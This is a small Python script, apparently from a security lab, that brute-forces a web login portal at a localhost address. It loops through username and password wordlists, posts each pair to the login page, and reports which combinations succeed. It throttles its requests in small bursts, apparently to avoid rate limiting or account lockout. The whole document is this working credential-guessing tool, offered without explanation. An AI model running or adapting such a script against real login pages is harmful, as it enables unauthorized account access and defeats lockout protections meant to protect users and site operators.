import requests
import re
from time import sleep
user_file = "users.txt"
password_file = "passwords.txt"
def send_login_request():
    attempts = 2
    count = 0
    delay = 5
    #username = input("Enter username: ")
    #password = input("Enter password: ")
    
    with open(password_file,  "r") as passwords:
        for password in passwords:
            if count == attempts:
                sleep(delay)
                count = 0
            count += 1
            with open(user_file, "r") as usernames:
                for username in usernames:
                    # remove newlines
                    username = username.strip()
                    password = password.strip()
                    try:
                        res = requests.post("http://localhost:8000/custom_login_portal.php", data={"username": username, "password": password})
                        #print("DEBUG! res.text:", res.text)
                        if re.search(r"OK", res.text):
                            print(f"auth successful using credentials {username}:{password}")
                        elif re.search(r"failed", res.text):
                            print(f"auth failed using credentials {username}:{password}")
                        else:
                            print(f"unable to determine auth status using credentials {username}:{password}")
                    except requests.RequestException as e:
                        print("Error:", e)

if __name__ == "__main__":
    send_login_request()